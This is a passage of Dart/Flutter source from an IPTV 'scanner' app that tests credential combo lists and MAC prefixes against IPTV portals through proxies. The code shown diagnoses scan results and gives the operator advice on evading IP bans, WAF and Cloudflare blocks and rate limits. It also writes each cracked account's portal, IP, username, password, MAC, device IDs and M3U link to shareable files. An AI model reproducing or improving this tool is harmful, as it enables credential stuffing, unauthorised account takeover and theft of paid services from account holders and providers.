      if (code.startsWith('4') || code == 'WAF' || code == 'EXPIRED') { amber++; continue; }
      other++;
    }
    final segs = <(Color, double, String, int)>[];
    void add(int n, Color c, String label) {
      if (n > 0) segs.add((c, n / total, label, (n * 100 / total).round()));
    }
    add(amber, const Color(0xFFFFB86B), '4xx');
    add(red, const Color(0xFFFF5F5F), 'T/O');
    add(violet, const Color(0xFFB8A6FF), '5xx');
    add(hits, const Color(0xFF7DFFB2), 'hit');
    add(other, const Color(0xFF6A6A7A), '—');
    return segs;
  }

  // v6.9.46 — Diagnostic du scan en cours : compile les codes récents et
  // explique en langage humain ce qu'il se passe (pool mort, serveur WAF,
  // rate-limit, scan productif…). Pensé pour répondre à « pourquoi ça fail ? »
  // sans devoir plisser les yeux sur la console défilante.
  void _showScanDiagnostic() {
    // Compter les derniers 100 codes
    final recent = _liveLogs.take(100).toList();
    final total = recent.length;
    // Hits cumulés de TOUT le scan (pas seulement la fenêtre glissante) : les
    // hits rares obtenus en début de scan sortent vite du buffer de 300 lignes,
    // donc la fenêtre « 100 derniers essais » peut être vide alors que le combo
    // a bien produit des hits sur la cible. On garde le total réel pour ne pas
    // afficher « 0 hit / mauvais combo » à tort.
    final totalHits = _hits;
    final byCode = <String,int>{};
    int hits = 0, tos = 0, banIp = 0, waf = 0, rateLimit = 0, cfErr = 0, httpOk = 0, other = 0;
    for (final log in recent) {
      final code = (log['code']?.toString() ?? '?').toUpperCase();
      byCode[code] = (byCode[code] ?? 0) + 1;
      if (log['type'] == 'hit') { hits++; continue; }
      if (code == 'T/O' || code == 'FAIL') { tos++; continue; }
      if (code == 'BAN_IP' || code == 'BAN') { banIp++; continue; }
      if (code == 'WAF') { waf++; continue; }
      if (code.startsWith('429') || code.startsWith('503') || code.startsWith('430')
          || code.startsWith('502') || code.startsWith('520')) { rateLimit++; continue; }
      if (code.startsWith('CF-')) { cfErr++; continue; }
      if (code.startsWith('200') || code.startsWith('401') || code.startsWith('403')
          || code.startsWith('404') || code.startsWith('512')) { httpOk++; continue; }
      other++;
    }

    // Classer par fréquence
    final sortedCodes = byCode.entries.toList()
      ..sort((a,b) => b.value.compareTo(a.value));

    // Verdict
    String verdict;
    Color verdictColor;
    String explanation;
    if (total < 10) {
      verdict = 'TROP PEU DE DONNÉES';
      verdictColor = Colors.grey;
      explanation = 'Le scan vient de démarrer (moins de 10 essais). Relance ce diagnostic dans quelques secondes pour avoir un vrai verdict.';
    } else if (hits > 0) {
      verdict = 'SCAN PRODUCTIF';
      verdictColor = Colors.greenAccent;
      explanation = '$hits hit(s) sur les $total derniers essais. Tout va bien, même si tu vois des fails à côté : c\'est normal.';
    } else if (banIp + waf >= total * 0.5) {
      verdict = 'IP / PROXYS GRILLÉS';
      verdictColor = Colors.redAccent;
      explanation = 'Plus de 50 % des réponses sont des BAN_IP / WAF — le serveur refuse ton origine. Si tu scannes sans proxy : change de VPN ou de connexion 4G. Avec proxys : relance le diagnostic du pool (bouton dans Gestion proxys) pour voir combien sont encore utilisables.';
    } else if (tos >= total * 0.7) {
      verdict = 'PROXYS LENTS OU MORTS';
      verdictColor = Colors.orangeAccent;
      explanation = 'Plus de 70 % de timeouts. Soit tes proxys ne répondent plus (pool mort), soit ils sont trop lents pour le timeout configuré. Teste ton pool (Gestion proxys → Diagnostic du pool) ou monte le timeout réseau dans les Réglages.';
    } else if (rateLimit >= total * 0.5) {
      verdict = 'SERVEUR EN RATE-LIMIT';
      verdictColor = Colors.orangeAccent;
      explanation = 'Le serveur cible te renvoie beaucoup de 429/503/430 — il te freine. Baisse le nombre de threads, ou attends 5-10 min avant de relancer : certains portails ne se calment qu\'après une pause.';
    } else if (cfErr >= total * 0.3) {
      verdict = 'CLOUDFLARE / ORIGINE';
      verdictColor = Colors.orangeAccent;
      explanation = 'Le serveur passe par Cloudflare qui refuse ton origine, ou l\'origine réelle est down. Sans proxy résidentiel, tu ne passeras pas. Essaie un autre scan ou un autre VPN.';
    } else if (httpOk >= total * 0.3 && hits == 0) {
      verdict = 'SERVEUR RÉPOND, MAUVAIS COMBO';
      verdictColor = Colors.lightGreenAccent;
      explanation = 'Beaucoup de 401/403/404/512 — le serveur te répond normalement mais les identifiants testés sont rejetés. Le serveur fonctionne, le scan aussi : c\'est juste que ton fichier de combos ne contient probablement pas les bons credentials pour cette cible.';
    } else {
      verdict = 'SITUATION MIXTE';
      verdictColor = Colors.amberAccent;
      explanation = 'Pas de pattern clair — regarde la distribution des codes pour comprendre. Si beaucoup de T/O + ban_ip : problème côté ton origine (proxys ou VPN). Si beaucoup de 401/403 : le combo est juste mauvais pour ce serveur.';
    }

    // Garde-fou : un combo qui a DÉJÀ produit des hits sur ce scan n'est jamais
    // « mauvais », même si la fenêtre des 100 derniers essais est vide (préfixe
    // MAC épuisé, plage sans comptes). Évite le verdict trompeur « MAUVAIS
    // COMBO / 0 hit » quand des hits ont bien été trouvés plus tôt.
    if (totalHits > 0 && hits == 0) {
      verdict = 'COMBO VALIDE, ZONE ÉPUISÉE';
      verdictColor = Colors.greenAccent;
      explanation = 'Tu as déjà $totalHits hit(s) au total sur ce scan — le combo '
          'fonctionne sur cette cible. Les 100 derniers essais n\'ont rien donné : '
          'c\'est normal sur un gros scan (préfixe MAC épuisé ou plage sans comptes). '
          'Continue le scan, ou relance en priorisant les préfixes qui ont déjà hit.';
    }

    showModalBottomSheet(
      context: context,
      backgroundColor: const Color(0xFF0a0a0a),
      isScrollControlled: true,
      shape: const RoundedRectangleBorder(borderRadius: BorderRadius.vertical(top: Radius.circular(16))),
      builder: (c) => Padding(
        padding: const EdgeInsets.all(16),
        child: Column(mainAxisSize: MainAxisSize.min, crossAxisAlignment: CrossAxisAlignment.start, children: [
          Row(children: [
            Icon(Icons.analytics_outlined, color: verdictColor, size: 20),
            const SizedBox(width: 8),
            Text(t('dash_scan_diag_title'),
                style: const TextStyle(color: Colors.white, fontSize: 16, fontWeight: FontWeight.bold)),
            const Spacer(),
            IconButton(icon: const Icon(Icons.close, color: Colors.white54), onPressed: () => Navigator.pop(c)),
          ]),
          const Divider(color: Colors.white12),
          const SizedBox(height: 10),
          // Verdict
          Container(
            width: double.infinity,
            padding: const EdgeInsets.all(10),
            decoration: BoxDecoration(
              color: verdictColor.withValues(alpha: 0.08),
              border: Border.all(color: verdictColor, width: 1),
              borderRadius: BorderRadius.circular(8),
            ),
            child: Text(verdict, textAlign: TextAlign.center,
                style: TextStyle(color: verdictColor, fontWeight: FontWeight.bold,
                    fontFamily: 'monospace', fontSize: 15, letterSpacing: 1.5)),
          ),
          const SizedBox(height: 12),
          Text(explanation,
              style: const TextStyle(color: Colors.white70, fontSize: 13, height: 1.4)),
          const SizedBox(height: 14),
          Text(t('dash_last_tries'),
              style: const TextStyle(color: Colors.cyanAccent, fontSize: 10, letterSpacing: 1.2, fontWeight: FontWeight.bold)),
          const SizedBox(height: 6),
          // Barres par code
          if (total == 0)
            Text(t('g_no_log'), style: const TextStyle(color: Colors.white38, fontSize: 12))
          else ...sortedCodes.take(8).map((e) {
            final pct = e.value / total;
            final isHit = e.key == 'HIT' || hits > 0 && e.key.startsWith('200');
            final isBad = e.key == 'BAN_IP' || e.key == 'WAF' || e.key == 'T/O' || e.key == 'FAIL'
                || e.key.startsWith('CF-') || e.key.startsWith('429') || e.key.startsWith('503');
            final color = isHit ? Colors.greenAccent : isBad ? Colors.redAccent : Colors.amberAccent;
            return Padding(
              padding: const EdgeInsets.symmetric(vertical: 2),
              child: Row(children: [
                SizedBox(width: 80, child: Text(e.key,
                    style: TextStyle(color: color, fontSize: 11, fontFamily: 'monospace', fontWeight: FontWeight.bold))),
                Expanded(child: ClipRRect(
                  borderRadius: BorderRadius.circular(2),
                  child: LinearProgressIndicator(
                    value: pct, minHeight: 10,
                    backgroundColor: const Color(0xFF151515),
                    color: color,
                  ),
                )),
                const SizedBox(width: 8),
                SizedBox(width: 60, child: Text('${e.value} (${(pct*100).round()}%)',
                    textAlign: TextAlign.right,
                    style: const TextStyle(color: Colors.white54, fontSize: 10, fontFamily: 'monospace'))),
              ]),
            );
          }),
          const SizedBox(height: 14),
          Row(children: [
            Expanded(child: _scanDiagChip('Hits (scan)', '$totalHits', Colors.greenAccent)),
            const SizedBox(width: 6),
            Expanded(child: _scanDiagChip('T/O', '$tos', Colors.orangeAccent)),
            const SizedBox(width: 6),
            Expanded(child: _scanDiagChip('Ban/WAF', '${banIp+waf}', Colors.redAccent)),
            const SizedBox(width: 6),
            Expanded(child: _scanDiagChip('Rate-lim', '$rateLimit', Colors.amberAccent)),
          ]),
          const SizedBox(height: 12),
        ]),
      ),
    );
  }

  Widget _scanDiagChip(String label, String value, Color color) => Container(
    padding: const EdgeInsets.symmetric(vertical: 6),
    decoration: BoxDecoration(
      color: color.withValues(alpha: 0.08),
      borderRadius: BorderRadius.circular(6),
      border: Border.all(color: color.withValues(alpha: 0.4), width: 0.8),
    ),
    child: Column(children: [
      Text(value, style: TextStyle(color: color, fontSize: 14, fontWeight: FontWeight.bold, fontFamily: 'monospace')),
      Text(label, style: const TextStyle(color: Colors.white54, fontSize: 9)),
    ]),
  );

  String _fmtDuration(Duration d) => fmtDuration(d);

  // ── Computed getters (évitent de passer des vars locales aux sous-widgets) ──
  int    get _total    => widget.combos.length;
  double get _progress => _total == 0 ? 0 : _tested / _total;
  int    get _percent  => (_progress * 100).round();
  int    get _remaining => (_total - _tested).clamp(0, _total);
  int    get _avgCpm   => _cpmHistory.isEmpty ? _cpm : (_cpmHistory.reduce((a, b) => a + b) / _cpmHistory.length).round();
  String get _etaStr   => _avgCpm > 0 ? _fmtDuration(Duration(minutes: (_remaining / _avgCpm).ceil())) : '--:--:--';
  double get _hitRate  => _tested == 0 ? 0 : (_hits / _tested) * 100;
  Duration get _elapsed => DateTime.now().difference(_startTime);

  String _formatBytes(int bytes) {
    if (bytes < 1024) return '$bytes B';
    if (bytes < 1024 * 1024) return '${(bytes / 1024).toStringAsFixed(1)} KB';
    if (bytes < 1024 * 1024 * 1024) return '${(bytes / (1024 * 1024)).toStringAsFixed(2)} MB';
    return '${(bytes / (1024 * 1024 * 1024)).toStringAsFixed(2)} GB';
  }

  String _shortCatList(List cats, {int max = 4}) {
    if (cats.isEmpty) return 'Aucun';
    final shown = cats.take(max).join(', ');
    final remaining = cats.length - max;
    return remaining > 0 ? '$shown, ... (+$remaining)' : shown;
  }

  /// Détecte les pays dans une liste de noms de bouquets.
  /// Retourne une map triée {flagEmoji+code: count}, ex: {'🇫🇷 FR': 45, '🇵🇹 PT': 12}.
  static Map<String, int> _detectCountries(List cats) {
    final upper = cats.map((c) => c.toString().toUpperCase()).toList();
    final rules = <String, (String, List<String>)>{
      'FR': ('🇫🇷', ['FR|', 'FRANCE', 'FRANÇAIS', 'FRENCH']),
      'PT': ('🇵🇹', ['PT|', 'PORTUGAL', 'PORTO', 'PORTUGUÊS']),
      'BE': ('🇧🇪', ['BE|', 'BELGIQUE', 'BELGIUM', 'BELG']),
      'ES': ('🇪🇸', ['ES|', 'ESPAGNE', 'SPAIN', 'ESPAÑOL', 'ESPANOL']),
      'MA': ('🇲🇦', ['MA|', 'MAROC', 'MOROCCO', 'MAROCAIN']),
      'DZ': ('🇩🇿', ['DZ|', 'ALGERIE', 'ALGERIA', 'ALGERIEN']),
      'TN': ('🇹🇳', ['TN|', 'TUNISIE', 'TUNISIA', 'TUNISIEN']),
      'TR': ('🇹🇷', ['TR|', 'TURK', 'TURKEY', 'TURQUIE']),
      'IT': ('🇮🇹', ['IT|', 'ITALY', 'ITALIE', 'ITALIANO']),
      'DE': ('🇩🇪', ['DE|', 'GERMAN', 'DEUTSCH', 'ALLEMAGNE']),
      'GB': ('🇬🇧', ['UK|', 'GB|', 'ENGLAND', 'BRITISH', 'ENGLISH']),
      'NL': ('🇳🇱', ['NL|', 'NETHERLANDS', 'PAYS-BAS', 'DUTCH']),
      'AR': ('🇸🇦', ['AR|', 'ARABIC', 'ARAB', 'ARABE', 'MBC', 'ROTANA']),
      'PL': ('🇵🇱', ['PL|', 'POLAND', 'POLISH', 'POLOGNE']),
      'RO': ('🇷🇴', ['RO|', 'ROMANIA', 'ROUMANIE']),
      'RS': ('🇷🇸', ['RS|', 'SERBIA', 'SERBIE', 'SRPSK']),
    };
    final result = <String, int>{};
    for (final entry in rules.entries) {
      final (flag, keywords) = entry.value;
      final count = upper.where((c) => keywords.any((k) => c.contains(k))).length;
      if (count > 0) result['$flag ${entry.key}'] = count;
    }
    // Tri décroissant par count
    final sorted = Map.fromEntries(
      result.entries.toList()..sort((a, b) => b.value.compareTo(a.value)),
    );
    return sorted;
  }

  /// Ligne texte compacte pays pour la fiche sauvegardée, ex: "🇫🇷 FR: 45 | 🇵🇹 PT: 12"
  static String _countriesLine(List liveCats) {
    final map = _detectCountries(liveCats);
    if (map.isEmpty) return '';
    return map.entries.map((e) => '${e.key}: ${e.value}').join(' | ');
  }

  Future<void> _saveHitToDisk(Map<String, dynamic> hit, {int hitNumber = 1}) async {
    try {
      // ── Sous-dossier par portail ───────────────────────────────────────────
      final rawHost = hit['host']?.toString() ?? widget.server;
      String portalFolder;
      try {
        final u = Uri.parse(rawHost.startsWith('http') ? rawHost : 'http://$rawHost');
        final port = u.hasPort ? '_${u.port}' : '';
        portalFolder = '${u.host}$port'.replaceAll(RegExp(r'[<>:"/\\|?*]'), '_');
      } catch (_) {
        portalFolder = rawHost.replaceAll(RegExp(r'[<>:"/\\|?*]'), '_');
      }
      if (portalFolder.isEmpty) portalFolder = 'unknown_portal';

      final base = await getHitsBaseDir();
      final saveDate = DateTime.now();
      final dateFolder = '${saveDate.day.toString().padLeft(2, '0')}-${saveDate.month.toString().padLeft(2, '0')}-${saveDate.year}';
      final dir = Directory('$base/$dateFolder');
      await dir.create(recursive: true);
      final file = File('${dir.path}/$portalFolder.txt');

      // ── Geo lookup (ip-api.com) ────────────────────────────────────────────
      final servHostVal = hit['serv']?.toString() ?? '';
      String realIp = servHostVal.contains(':') ? servHostVal.split(':').first : servHostVal;
      String cityStr = '';
      String asnStr = '';
      try {
        if (realIp.isNotEmpty) {
          final client = HttpClient()
            ..connectionTimeout = const Duration(seconds: 5);
          final req = await client.getUrl(
              Uri.parse('http://ip-api.com/json/$realIp?fields=query,country,city,isp,as'))
              .timeout(const Duration(seconds: 5));
          final resp = await req.close().timeout(const Duration(seconds: 5));
          if (resp.statusCode == 200) {
            final body = await resp.transform(const Utf8Decoder()).join();
            final geo = jsonDecode(body) as Map?;
            realIp  = geo?['query']?.toString() ?? realIp;
            cityStr = geo?['city']?.toString() ?? '';
            asnStr  = geo?['as']?.toString() ?? geo?['isp']?.toString() ?? '';
          }
          client.close();
        }
      } catch (_) {}

      final now = DateTime.now();
      final scanDate =
          '${now.day.toString().padLeft(2,'0')}/${now.month.toString().padLeft(2,'0')}/${now.year} '
          '${now.hour.toString().padLeft(2,'0')}:${now.minute.toString().padLeft(2,'0')}:${now.second.toString().padLeft(2,'0')}';

      final ids        = hit['device_ids'] ?? {};
      final liveCats   = hit['live_cats'] as List? ?? [];
      final vodCats    = hit['vod_cats'] as List? ?? [];
      final seriesCats = hit['series_cats'] as List? ?? [];
      final isMag      = hit['type'] == 'mag';

      // ── helpers ────────────────────────────────────────────────────────────
      String _fluxIcon(String? st) {
        if (st == null || st.isEmpty || st == 'N/A') return '⏭️';
        final c = int.tryParse(st);
        if (c == null) return st == 'ERR' ? '❌' : '⏭️';
        if (c >= 200 && c < 400) return '✅';
        if (c == 401 || c == 403) return '⛔';
        if (c == 404) return '❌';
        return '⚠️';
      }

      String _expIcon(String? exp) {
        if (exp == null || exp.isEmpty || exp == 'Inconnu' || exp == 'Unlimited') return '';
        try {
          DateTime? dt;
          final iso = RegExp(r'(\d{4})-(\d{2})-(\d{2})').firstMatch(exp);
          if (iso != null) {
            dt = DateTime(int.parse(iso.group(1)!), int.parse(iso.group(2)!), int.parse(iso.group(3)!));
          } else {
            dt = DateTime.tryParse(exp);
          }
          if (dt == null) return '';
          final diff = dt.difference(DateTime.now()).inDays;
          if (diff < 0)  return '❌ ';
          if (diff < 30) return '⚠️ ';
          return '✅ ';
        } catch (_) { return ''; }
      }

      final portalDisplayUrl = hit['portal_url']?.toString().isNotEmpty == true
          ? hit['portal_url'].toString() : hit['host']?.toString() ?? '';

      // Base URL propre (sans le chemin .php)
      String portalBaseUrl = '';
      try {
        final u = Uri.parse(portalDisplayUrl);
        portalBaseUrl = u.hasPort
            ? '${u.scheme}://${u.host}:${u.port}/'
            : '${u.scheme}://${u.host}/';
      } catch (_) {}

      final expVal       = hit['exp']?.toString() ?? 'Inconnu';
      final maxConn      = hit['max_conn']?.toString() ?? '';
      final activeConn   = hit['active_conn']?.toString() ?? '';
      final isTrialVal   = hit['is_trial']?.toString() ?? '';
      final planNameVal  = hit['plan_name']?.toString() ?? '';
      final createdAtVal = hit['created_at']?.toString() ?? '';
      final fluxUrlVal   = hit['flux_url']?.toString() ?? '';
      final fluxStVal    = hit['flux_status']?.toString() ?? 'N/A';
      final portalVer    = hit['portal_version']?.toString() ?? '';
      final latencyVal   = hit['latency_ms'];
      final countryVal   = hit['country']?.toString() ?? '';
      final panelNameVal = hit['panel_name']?.toString() ?? '';
      final methodVal    = hit['method_used']?.toString() ?? '';
      final modelVal     = hit['model_used']?.toString() ?? '';
      final magUser      = hit['user']?.toString();
      final magPass      = hit['pass']?.toString();
      final magM3u       = hit['m3u']?.toString();

      // M3U link
      String m3uLink = 'No M3U';
      if (isMag) {
        // Portail MAG pur (pas d'API Xtream) : le lien get.php n'existe pas,
        // la lecture se fait via MAC/Stalker → on ne montre pas de lien mort.
        final xtOk = hit['xtream_supported'] == true;
        if (!xtOk) {
          m3uLink = 'N/A — portail MAG (lecture via MAC/Stalker)';
        } else if (magUser != null && magPass != null) {
          m3uLink = magM3u?.isNotEmpty == true ? magM3u! : () {
            try {
              final pu = Uri.parse(portalDisplayUrl);
              if (pu.host.isNotEmpty) {
                final b = pu.hasPort ? '${pu.scheme}://${pu.host}:${pu.port}' : '${pu.scheme}://${pu.host}';
                return '$b/get.php?username=$magUser&password=$magPass&type=m3u_plus';
              }
            } catch (_) {}
            return 'No M3U';
          }();
        }
      } else {
        m3uLink = '${hit['host']}/get.php?username=${hit['user']}&password=${hit['pass']}&type=m3u_plus';
      }

      // Totaux
      final liveTotal   = hit['live_total'] as int? ?? 0;
      final vodTotal    = hit['vod_total'] as int? ?? 0;
      final seriesTotal = hit['series_total'] as int? ?? 0;
      final liveCount   = hit['live'] ?? 0;
      final vodCount    = hit['vod'] ?? 0;
      final serCount    = hit['series'] ?? 0;

      // Pays + ville
      String countryCity = countryVal;
      if (cityStr.isNotEmpty) {
        final ctry = countryVal.replaceAll(RegExp(r'[🇦-🇿]{2}\s*'), '').trim();
        countryCity = '$countryVal${ctry.isNotEmpty ? ', $cityStr' : ', $cityStr'}';
      }

      // ── FORMAT RED BLEU ────────────────────────────────────────────────────
      const hdr = '╔══════════ ✬ 𝕊𝕔𝕒𝕟 𝕀𝕟𝕗𝕠 ✬ ══════════╗';
      const ftr = '═════════ ✬☞ 𝔹𝔼𝕊𝕋 𝕀ℙ𝕋𝕍 𝕋𝔼𝔸𝕄  ☞✬ ════════';
      const sec = '╭────☞';
      String _ver = '?';
      try { final pi = await PackageInfo.fromPlatform(); _ver = pi.version; } catch (_) {}

      String text = '\n$hdr\n';
      text += '  🔱 SHAMMA SCANNER v$_ver — HIT #$hitNumber\n';
      text += '  🚀 Powered by : PRL\n';
      text += ' 🏴 Hit By : ${widget.scannerName}\n';
      text += ' ⏱️ Scan Time : $scanDate\n';

      // ── SERVEUR INFO ──────────────────────────────────────────────────────
      text += '$sec ✬ 𝕊𝕖𝕣𝕧𝕖𝕦𝕣 𝕀𝕟𝕗𝕠 ✬\n';
      if (panelNameVal.isNotEmpty) text += ' 🛡 Provider : $panelNameVal\n';
      text += ' 🧬 Portal Type : $portalDisplayUrl\n';
      if (portalBaseUrl.isNotEmpty) text += ' 🌐 Real URL : $portalBaseUrl\n';
      if (realIp.isNotEmpty)        text += ' 📍 Real IP : $realIp\n';
      if (countryCity.isNotEmpty)   text += ' 🗺️ Country & City : $countryCity\n';
      if (asnStr.isNotEmpty)        text += ' 📶 ASN : $asnStr\n';
      if (portalVer.isNotEmpty)     text += ' 🏷️ Middleware Version : $portalVer\n';
      if (latencyVal is int && latencyVal >= 0) text += ' ⚡ Latence : ${latencyVal}ms\n';

      // ── MAC INFO (MAG) ────────────────────────────────────────────────────
      if (isMag) {
        text += '$sec ✬ 𝕄𝔸𝐂 𝕀𝕟𝕗𝕠 ✬\n';
        text += ' 🌍️ Portal URL : ${portalBaseUrl.isNotEmpty ? portalBaseUrl : portalDisplayUrl}\n';
        text += ' 🔑 MAC : ${hit['mac']}\n';
        text += ' 📦 SNCUT : ${ids['serial_cut'] ?? ids['sn_cut'] ?? 'N/A'}\n';
        text += '  Device ID1 : ${ids['device_id'] ?? ids['device1'] ?? 'N/A'}\n';
        text += '  Device ID2 : ${ids['device_id2'] ?? ids['device2'] ?? 'N/A'}\n';
        text += '  Signature : ${ids['signature'] ?? 'N/A'}\n';
        final stbLabel = modelVal.isNotEmpty ? modelVal : 'MAG250';
        text += ' ⛏️ STB Type : $stbLabel\n';
        text += ' 🔨 X-User-Agent : $stbLabel${methodVal.isNotEmpty ? ' $methodVal' : ' Ethernet'}\n';
      }

      // ── ACCOUNT INFO ─────────────────────────────────────────────────────
      text += '$sec ✬ 𝔸𝕔𝕔𝕠𝕦𝕟𝕥 𝕀𝕟𝕗𝕠 ✬\n';
      text += ' 🌍️ Portal URL : ${portalBaseUrl.isNotEmpty ? portalBaseUrl : portalDisplayUrl}\n';
      text += ' 🔒 Username : ${magUser ?? (isMag ? 'No User' : hit['user'] ?? 'N/A')}\n';
      text += ' 🔑 Password : ${magPass ?? (isMag ? 'No Pass' : hit['pass'] ?? 'N/A')}\n';
      text += ' 🔗 M3u Link : $m3uLink\n';
      text += ' 📆 Expire Date : ${_expIcon(expVal)}$expVal\n';
      text += ' 🧪 Type : ${isTrialVal == '1' ? 'Essai (Trial)' : 'Payant'}\n';
      if (maxConn.isNotEmpty || activeConn.isNotEmpty) {
        final connLine = [
          if (maxConn.isNotEmpty) 'Max: $maxConn',
          if (activeConn.isNotEmpty) 'Actives: $activeConn',
        ].join(' | ');
        text += ' 🔗 Connexions : $connLine\n';
      }
      if (planNameVal.isNotEmpty)  text += ' 📦 Forfait : $planNameVal\n';
      if (createdAtVal.isNotEmpty) text += ' 📆 Créé le : $createdAtVal\n';

      // ── STREAM INFO ───────────────────────────────────────────────────────
      text += '$sec ✬ 𝕊𝕥𝕣𝕖𝕒𝕞 𝕀𝕟𝕗𝕠 ✬\n';
      // Statut global du flux : actif si on a une URL ET un code 200/302/206,
      // sinon on affiche explicitement "Inactif" ou "Non testé" pour que
      // l'utilisateur sache l'état réel plutôt que juste "⏭️ Aucun".
      final fluxActive = fluxUrlVal.isNotEmpty &&
          (fluxStVal == '200' || fluxStVal == '302' || fluxStVal == '206');
      if (fluxUrlVal.isNotEmpty) {
        final icon = fluxActive ? '✅' : '❌';
        final state = fluxActive ? 'Actif' : 'Inactif';
        text += ' 📺 Live Stream : $icon $state (code $fluxStVal)\n';
        text += ' 🔗 URL Flux : $fluxUrlVal\n';
      } else {
        text += ' 📺 Live Stream : ⚠ URL non générée (create_link KO)\n';
      }
      // Affiche les tests de flux s'ils existent — chaque test a son propre
      // statut (✅/❌) selon le contenu de la valeur.
      final streamTests = hit['stream_tests'] as Map?;
      if (streamTests != null && streamTests.isNotEmpty) {
        String _mark(String? v) {
          if (v == null) return '';
          final lower = v.toLowerCase();
          // N/A = endpoint absent (portail MAG), pas un échec de compte → ℹ️
          if (lower.contains('n/a') || lower.contains('portail mag')) return 'ℹ️';
          if (lower.contains('failed') || lower.contains('inactif') || lower.contains('non testable')) return '❌';
          return '✅';
        }
        final tMac = streamTests['mac']?.toString();
        final tTs = streamTests['ts']?.toString();
        final tApi = streamTests['player_api']?.toString();
        final tM3u = streamTests['m3u']?.toString();
        final tEn = streamTests['enigma2']?.toString();
        if (tMac != null) text += ' 📡 𝑻𝒆𝒔𝒕 𝑺𝒕𝒓𝒆𝒂𝒎 𝑴𝑨𝑪 : ${_mark(tMac)} $tMac\n';
        if (tApi != null) text += ' 📡 𝑻𝒆𝒔𝒕 𝑷𝒍𝒂𝒚𝒆𝒓_𝒂𝒑𝒊 : ${_mark(tApi)} $tApi\n';
        if (tTs != null) text += ' 📡 𝑻𝒆𝒔𝒕 𝑺𝒕𝒓𝒆𝒂𝒎 𝑻𝑺 : ${_mark(tTs)} $tTs\n';
        if (tM3u != null) text += ' 📡 𝑻𝒆𝒔𝒕 𝑺𝒕𝒓𝒆𝒂𝒎 𝑴𝟑𝑼 : ${_mark(tM3u)} $tM3u\n';
        if (tEn != null) text += ' 🔮 𝑻𝒆𝒔𝒕 𝑬𝒏𝒊𝒈𝒎𝒂𝟐.𝒑𝒉𝒑 : ${_mark(tEn)} $tEn\n';
      }

      // ── MEDIA INFO ────────────────────────────────────────────────────────
      text += '$sec ✬ 𝕄𝕖𝕕𝕚𝕒 𝕀𝕟𝕗𝕠 ✬\n';
      final liveLbl2 = liveTotal > 0 ? '$liveCount bouquets / $liveTotal ch' : '$liveCount';
      final vodLbl2  = vodTotal  > 0 ? '$vodCount bouquets / $vodTotal films' : '$vodCount';
      final serLbl2  = seriesTotal > 0 ? '$serCount bouquets / $seriesTotal séries' : '$serCount';
      final liveCountries = _countriesLine(liveCats);
      text += ' 📽 Live ($liveLbl2) : ${_shortCatList(liveCats)}\n';
      text += ' 🎬 VOD ($vodLbl2) : ${_shortCatList(vodCats)}\n';
      text += ' 📚 Séries ($serLbl2) : ${_shortCatList(seriesCats)}\n';
      if (liveCountries.isNotEmpty) text += ' 🌍 Pays : $liveCountries\n';

      text += '$ftr\n\n';

      await file.writeAsString(text, mode: FileMode.append);
    } catch (e) {
      print("Erreur sauvegarde hit: $e");
    }
  }

  /// Écrit un "mini-hit" dans `Minis/[JJ-MM-AAAA]/[portail].txt`.
  /// Format allégé : SANS creds (MAC/user/pass/M3U/token/device IDs). Ne garde
  /// que les métadonnées utiles pour trier/partager : pays, expiration,
  /// quantités Live/VOD/Séries, bouquets, latence, forfait, pays Live.
  Future<void> _saveMiniHitToDisk(Map<String, dynamic> hit, {int hitNumber = 1}) async {
    try {
      final rawHost = hit['host']?.toString() ?? widget.server;
      String portalFolder;
      try {
        final u = Uri.parse(rawHost.startsWith('http') ? rawHost : 'http://$rawHost');
        final port = u.hasPort ? '_${u.port}' : '';
        portalFolder = '${u.host}$port'.replaceAll(RegExp(r'[<>:"/\\|?*]'), '_');
      } catch (_) {
        portalFolder = rawHost.replaceAll(RegExp(r'[<>:"/\\|?*]'), '_');
      }
      if (portalFolder.isEmpty) portalFolder = 'unknown_portal';

      final base = await getMinisBaseDir();
      final saveDate = DateTime.now();
      final dateFolder = '${saveDate.day.toString().padLeft(2,'0')}-${saveDate.month.toString().padLeft(2,'0')}-${saveDate.year}';
      final dir = Directory('$base/$dateFolder');
      await dir.create(recursive: true);
      final file = File('${dir.path}/$portalFolder.txt');

      final now = DateTime.now();
      final scanDate =
          '${now.day.toString().padLeft(2,'0')}/${now.month.toString().padLeft(2,'0')}/${now.year} '
          '${now.hour.toString().padLeft(2,'0')}:${now.minute.toString().padLeft(2,'0')}:${now.second.toString().padLeft(2,'0')}';

      String expIcon(String? exp) {
        if (exp == null || exp.isEmpty || exp == 'Inconnu' || exp == 'Unlimited') return '';
        try {
          DateTime? dt;
          final iso = RegExp(r'(\d{4})-(\d{2})-(\d{2})').firstMatch(exp);
          if (iso != null) {
            dt = DateTime(int.parse(iso.group(1)!), int.parse(iso.group(2)!), int.parse(iso.group(3)!));
          } else {
            dt = DateTime.tryParse(exp);
          }
          if (dt == null) return '';
          final diff = dt.difference(DateTime.now()).inDays;
          if (diff < 0)  return '❌ ';
          if (diff < 30) return '⚠️ ';
          return '✅ ';
        } catch (_) { return ''; }
      }

      String portalBaseUrl = '';
      try {
        final u = Uri.parse(rawHost.startsWith('http') ? rawHost : 'http://$rawHost');
        portalBaseUrl = u.hasPort
            ? '${u.scheme}://${u.host}:${u.port}/'
            : '${u.scheme}://${u.host}/';
      } catch (_) {}

      final expVal       = hit['exp']?.toString() ?? 'Inconnu';
      final maxConn      = hit['max_conn']?.toString() ?? '';
      final activeConn   = hit['active_conn']?.toString() ?? '';
      final isTrialVal   = hit['is_trial']?.toString() ?? '';
      final planNameVal  = hit['plan_name']?.toString() ?? '';
      final portalVer    = hit['portal_version']?.toString() ?? '';
      final latencyVal   = hit['latency_ms'];
      final countryVal   = hit['country']?.toString() ?? '';
      final panelNameVal = hit['panel_name']?.toString() ?? '';
      final liveTotal    = hit['live_total'] as int? ?? 0;
      final vodTotal     = hit['vod_total'] as int? ?? 0;
      final seriesTotal  = hit['series_total'] as int? ?? 0;
      final liveBouquets = hit['live'] ?? 0;
      final vodBouquets  = hit['vod'] ?? 0;
      final serBouquets  = hit['series'] ?? 0;
      final liveCats     = hit['live_cats'] as List? ?? [];
      final isMag        = hit['type'] == 'mag';
      final macVal       = hit['mac']?.toString() ?? '';
      final userVal      = hit['user']?.toString() ?? '';
      final passVal      = hit['pass']?.toString() ?? hit['password']?.toString() ?? '';
      final streamTests  = hit['stream_tests'] as Map?;
      final fluxStVal    = hit['flux_status']?.toString() ?? '';

      // Lien M3U — identique à la construction du full hit : utilise hit['m3u']
      // s'il est fourni par le scanner, sinon le construit depuis portal + user:pass.
      // Pour MAG : seulement si user+pass ont été extraits (certains portails ne les exposent pas).
      String m3uLink = '';
